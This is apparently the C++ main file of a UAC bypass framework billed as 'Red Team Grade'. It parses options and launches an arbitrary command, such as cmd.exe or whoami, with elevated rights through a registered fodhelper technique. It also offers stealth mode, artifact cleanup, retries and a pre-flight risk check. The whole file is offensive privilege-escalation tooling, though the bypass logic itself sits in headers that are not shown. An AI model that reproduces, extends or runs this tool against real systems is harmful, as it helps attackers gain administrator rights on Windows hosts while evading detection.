#include "include/core/execution_orchestrator.h"
#include "include/core/decision_engine.h"
#include "include/core/environment_module.h"
#include "include/core/risk_assessment.h"
#include "include/techniques/fodhelper.h"
#include <windows.h>
#include <iostream>
#include <string>
#include <sstream>

using namespace UACApex;

static void print_banner() {
    std::wcout <<
        L"\n"
        L"  ╔═══════════════════════════════════════════════════════╗\n"
        L"  ║  UAC APEX FRAMEWORK  v4.0                           ║\n"
        L"  ║  Adaptive Elevation Framework (AEF)                 ║\n"
        L"  ║  Context-Aware · Resilient · Red Team Grade         ║\n"
        L"  ╚═══════════════════════════════════════════════════════╝\n"
        L"\n";
}

static void print_usage(const wchar_t* prog) {
    std::wcerr
        << L"Usage:\n"
        << L"  " << prog << L" [options] <command>\n\n"
        << L"Options:\n"
        << L"  -t <name>    Preferred technique (fodhelper, cmstp, computerdefaults)\n"
        << L"  -x <name>    Block technique\n"
        << L"  -s           Stealth mode\n"
        << L"  -c           Cleanup artifacts after execution\n"
        << L"  -r <n>       Max retries (default: 3)\n"
        << L"  -T <ms>      Timeout in milliseconds (default: 30000)\n"
        << L"  --dry-run    Pre-flight analysis only, do not execute\n"
        << L"  -h           Show this help\n\n"
        << L"Examples:\n"
        << L"  " << prog << L" cmd.exe\n"
        << L"  " << prog << L" -t fodhelper -s -c cmd.exe /k whoami\n"
        << L"  " << prog << L" --dry-run powershell.exe\n\n";
}

int wmain(int argc, wchar_t* argv[]) {
    print_banner();

    if (argc < 2) { print_usage(argv[0]); return 1; }

    ExecutionContext ctx;
    ctx.stealth_mode  = false;
    ctx.cleanup_after = false;
    ctx.max_retries   = 3;
    ctx.timeout_ms    = 30000;
    bool dry_run      = false;

    // Parse arguments
    for (int i = 1; i < argc; ++i) {
        std::wstring arg = argv[i];

        if (arg == L"-h" || arg == L"--help") {
            print_usage(argv[0]); return 0;
        } else if (arg == L"-s") {
            ctx.stealth_mode = true;
        } else if (arg == L"-c") {
            ctx.cleanup_after = true;
        } else if (arg == L"--dry-run") {
            dry_run = true;
        } else if (arg == L"-t" && i + 1 < argc) {
            ctx.preferred_techniques.push_back(
                std::string(argv[++i], argv[i] + wcslen(argv[i])));
        } else if (arg == L"-x" && i + 1 < argc) {
            ctx.blocked_techniques.push_back(
                std::string(argv[++i], argv[i] + wcslen(argv[i])));
        } else if (arg == L"-r" && i + 1 < argc) {
            ctx.max_retries = _wtoi(argv[++i]);
        } else if (arg == L"-T" && i + 1 < argc) {
            ctx.timeout_ms = (DWORD)_wtoi(argv[++i]);
        } else if (arg[0] != L'-') {
            ctx.target_command = arg;
            for (int j = i + 1; j < argc; ++j)
                ctx.arguments.push_back(argv[j]);
            break;
        }
    }

    if (ctx.target_command.empty()) {
        std::wcerr << L"[!] No command specified.\n";
        print_usage(argv[0]);
        return 1;
    }

    // Register techniques
    TechniqueRegistry::instance().register_technique(
        std::make_unique<FodhelperTechnique>());

    // Build orchestrator
    auto orchestrator = std::make_unique<ExecutionOrchestrator>(
        std::make_unique<AdaptiveDecisionEngine>(),
        std::make_unique<WindowsEnvironmentModule>(),
        std::make_unique<DefaultRiskAssessor>()
    );
    orchestrator->set_max_retries(ctx.max_retries);
    orchestrator->set_timeout_ms(ctx.timeout_ms);

    if (dry_run) {
        std::wcout << L"[*] Dry-run mode: pre-flight analysis only\n";
        auto report = orchestrator->pre_flight_analysis(ctx);
        std::wcout
            << L"[*] Risk score:   " << report.risk_score << L"\n"
            << L"[*] Safe proceed: " << (report.is_safe_to_proceed ? L"Yes" : L"No") << L"\n"
            << L"[*] Technique:    " << std::wstring(
                report.selected_technique.begin(), report.selected_technique.end()) << L"\n"
            << L"[*] Analysis:     " << report.analysis_time.count() << L"ms\n";
        return report.is_safe_to_proceed ? 0 : 1;
    }

    // Execute
    std::wcout << L"[*] Executing: " << ctx.target_command << L"\n";
    auto result = orchestrator->execute(ctx);

    if (result.success) {
        std::wcout << L"[+] Success via " 
                   << std::wstring(result.technique_used.begin(), result.technique_used.end())
                   << L" (retries: " << result.retry_count << L")\n";
        return 0;
    } else {
        std::wcerr << L"[-] Failed: "
                   << std::wstring(result.error_message.begin(), result.error_message.end())
                   << L"\n";
        return 1;
    }
}
